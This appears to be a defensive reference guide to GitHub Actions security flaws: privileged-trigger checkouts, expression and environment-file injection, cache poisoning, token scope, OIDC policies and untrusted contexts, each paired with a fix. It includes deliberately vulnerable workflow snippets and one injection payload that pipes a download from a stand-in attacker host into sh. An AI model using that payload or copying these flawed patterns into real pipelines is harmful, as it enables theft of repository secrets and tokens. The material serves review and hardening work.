# GitHub Actions attack patterns

Worked in the order step 3 of the skill checks them, which is roughly the order they are exploited in practice. Each entry: what it looks like, who can trigger it, what they leave with, and the fix. A pattern without the second and third halves is a style note — rank it by the trust map, not by this list.

## Contents

1. Untrusted code under a privileged trigger
2. Expression injection into shell and scripts
3. Environment-file injection
4. Artifact and cache poisoning
5. Token scope
6. Credentials persisted into the workspace
7. `secrets: inherit`
8. Self-hosted runners
9. OIDC trust policies
10. Bot-identity checks
11. Attacker-controlled contexts

---

## 1. Untrusted code under a privileged trigger

**Looks like:**

```yaml
on: pull_request_target
jobs:
  preview:
    steps:
      - uses: actions/checkout@<sha>
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm run build
```

`pull_request_target` runs in the **base** repository's context: secrets are present and `GITHUB_TOKEN` can write. `pull_request` from a fork gets neither. Checking out the head ref under `pull_request_target` and then running anything that reads the checkout — `npm ci` (install scripts), `make`, a test runner, a local `uses: ./` action, even a linter with a plugin config — executes the fork's code with the base repository's credentials.

The same shape appears under `issue_comment` (a `/deploy` or `/test` comment bot that checks out the PR head) and under `workflow_run` (a privileged follow-up that checks out or executes what the PR-triggered run produced).

**Who:** anyone who can open a pull request, which on a public repository is anyone with an account. Fork-PR approval settings do **not** gate `pull_request_target` — it runs without approval.

**Leaves with:** every secret the job names, and a write token for the repository: push to unprotected branches, create releases, poison caches.

**Fix:** use `pull_request` when the job needs the PR's code and no secrets. When it needs both — a preview deploy for fork PRs — split it: an unprivileged `pull_request` workflow builds and uploads an artifact, and a `workflow_run` workflow downloads it, treats it strictly as data (section 4), and deploys. A label-gated `pull_request_target` (`if: contains(github.event.pull_request.labels.*.name, 'safe-to-test')`) is a maintainer review step, and it is only as good as the review: the label must be removed on every new push, or the reviewed commit is not the one that runs.

## 2. Expression injection into shell and scripts

**Looks like:**

```yaml
- run: echo "Checking ${{ github.event.pull_request.title }}"
- uses: actions/github-script@<sha>
  with:
    script: console.log("${{ github.event.issue.body }}")
```

`${{ }}` is substituted into the script text **before** the shell parses it. A PR titled `a"; curl -sSfL https://evil.example/x | sh; echo "` is a command. Quoting inside the template does not help — the attacker supplies the closing quote.

**Who:** anyone who can set the text — see section 11 for the contexts. A branch name is enough: `github.head_ref` is attacker-chosen and may contain `$(…)` and backticks.

**Leaves with:** whatever the job can reach. Under `pull_request` from a fork that is a read token and no secrets; under any privileged trigger it is everything.

**Fix:** pass the value through the environment, where the shell treats it as data:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking $TITLE"
```

In `github-script`, read `context.payload.pull_request.title` rather than templating it into the script. Inputs to `workflow_dispatch` and `workflow_call` are attacker-controlled when the caller is.

## 3. Environment-file injection

**Looks like:** `echo "VERSION=${{ github.event.pull_request.title }}" >> "$GITHUB_ENV"`, or writing any untrusted value to `$GITHUB_ENV`, `$GITHUB_PATH` or `$GITHUB_OUTPUT`.

A newline in the value starts a new variable. An attacker who can set `LD_PRELOAD`, `NODE_OPTIONS`, `BASH_ENV` or `PATH` for every later step controls those steps, including ones that never touch the input.

**Fix:** do not write untrusted values to the environment files. If a later step needs the value, pass it as a step output read through `env:` (section 2), and reject values containing newlines. `ACTIONS_ALLOW_UNSECURE_COMMANDS: true` anywhere re-enables the deprecated `::set-env` workflow command and is a finding on its own.

## 4. Artifact and cache poisoning

**Artifacts.** A `workflow_run` workflow that downloads an artifact from a PR-triggered run is reading attacker-produced bytes. Unzipping it over the workspace can overwrite scripts the privileged job then runs; reading a file from it into `$GITHUB_ENV` is section 3; `gh pr comment --body-file` from it is fine. Treat every artifact from an untrusted run as data: extract to a separate directory, validate the shape, never execute or source it.

**Caches.** A cache written by a job running untrusted code can be restored by a later privileged job if their keys and scope overlap. A `pull_request_target` job runs in the base branch's cache scope, so a poisoned cache it saves is restored by release workflows on that branch. Release and publish jobs should not restore caches that untrusted jobs can write; where the build needs speed, key release caches so that nothing untrusted can produce the key.

## 5. Token scope

**Looks like:** no `permissions:` block anywhere, or `permissions: write-all`.

Without a block, `GITHUB_TOKEN` gets the repository's or organization's default — read-only for most repositories created since early 2023, write for many older ones and for any org that changed it. Read the actual default (`references/pinning.md`, settings section) instead of assuming.

**Fix:** a top-level block that grants nothing, and per-job grants for exactly what each job does:

```yaml
permissions: {}
jobs:
  release:
    permissions:
      contents: write   # create the release
      id-token: write   # OIDC to the registry
```

Once any scope is listed, every unlisted scope is `none`. A job that only checks out code needs `contents: read`.

## 6. Credentials persisted into the workspace

`actions/checkout` writes the token into `.git/config` by default (`persist-credentials: true`) so later `git push` works. Any step that runs untrusted code can read it, and any step that uploads the workspace as an artifact publishes it — public repositories serve artifacts to anyone.

**Fix:** `persist-credentials: false` on every checkout that does not push, and never upload the repository root as an artifact.

## 7. `secrets: inherit`

A caller that invokes a reusable workflow with `secrets: inherit` hands it every repository and organization secret the caller can see, whether it uses them or not. If the reusable workflow lives in another repository, its owners now hold your secrets on every run.

**Fix:** pass named secrets explicitly, and pin the reusable workflow's `uses:` to a SHA like any action.

## 8. Self-hosted runners

On a public repository, a fork PR running `pull_request` on a self-hosted runner executes a stranger's code on your machine. On a persistent runner it can leave a process behind that reads the next job's secrets, or reach the network the runner sits in.

**Fix:** no self-hosted runners for public repositories unless they are ephemeral (one job, then destroyed) and in a runner group that public repositories cannot use. For private repositories, check which runner groups each repository can reach — a runner provisioned for one sensitive repository is often available to the whole organization.

## 9. OIDC trust policies

`id-token: write` lets a job mint a token the cloud provider exchanges for credentials. The cloud side's trust policy decides which jobs qualify, and it is outside this repository — read it in the cloud account. The failure is a subject condition that is too wide: `repo:org/*` lets any repository in the organization assume the role, and `repo:org/app:*` lets any branch, tag or pull request of one.

**Fix:** match the subject to an environment or a protected ref (`repo:org/app:environment:production`, `repo:org/app:ref:refs/heads/main`) and pin the audience. An environment with required reviewers turns the deploy role into a role a reviewer approves.

## 10. Bot-identity checks

`if: github.actor == 'dependabot[bot]'` is meant to auto-approve or auto-merge bot PRs. `github.actor` is whoever triggered the **latest** event, not who wrote the commits. An attacker who gets Dependabot to push to a branch they control can make it read `dependabot[bot]` on a PR whose code is theirs.

**Fix:** check the PR's author, `github.event.pull_request.user.login`, and do not grant privilege on a check that a re-run can change. Dependabot PRs already run with read-only tokens and Dependabot secrets only; a workflow that undoes that should be explicit about it.

## 11. Attacker-controlled contexts

Treat every one of these as untrusted text in sections 2 and 3:

- `github.head_ref`, `github.event.pull_request.head.ref`, `…head.label`, `…head.repo.default_branch`
- `github.event.pull_request.title`, `…body`
- `github.event.issue.title`, `…body`
- `github.event.comment.body`, `github.event.review.body`, `github.event.review_comment.body`
- `github.event.discussion.title`, `…body`
- `github.event.commits.*.message`, `…author.name`, `…author.email`
- `github.event.head_commit.message`, `…author.name`, `…author.email`
- `github.event.pages.*.page_name`
- `github.event.workflow_run.head_branch`, `…head_commit.message`, `…display_title`
- `inputs.*` from `workflow_dispatch` or `workflow_call`, when the caller is not trusted
- Any step output derived from the above
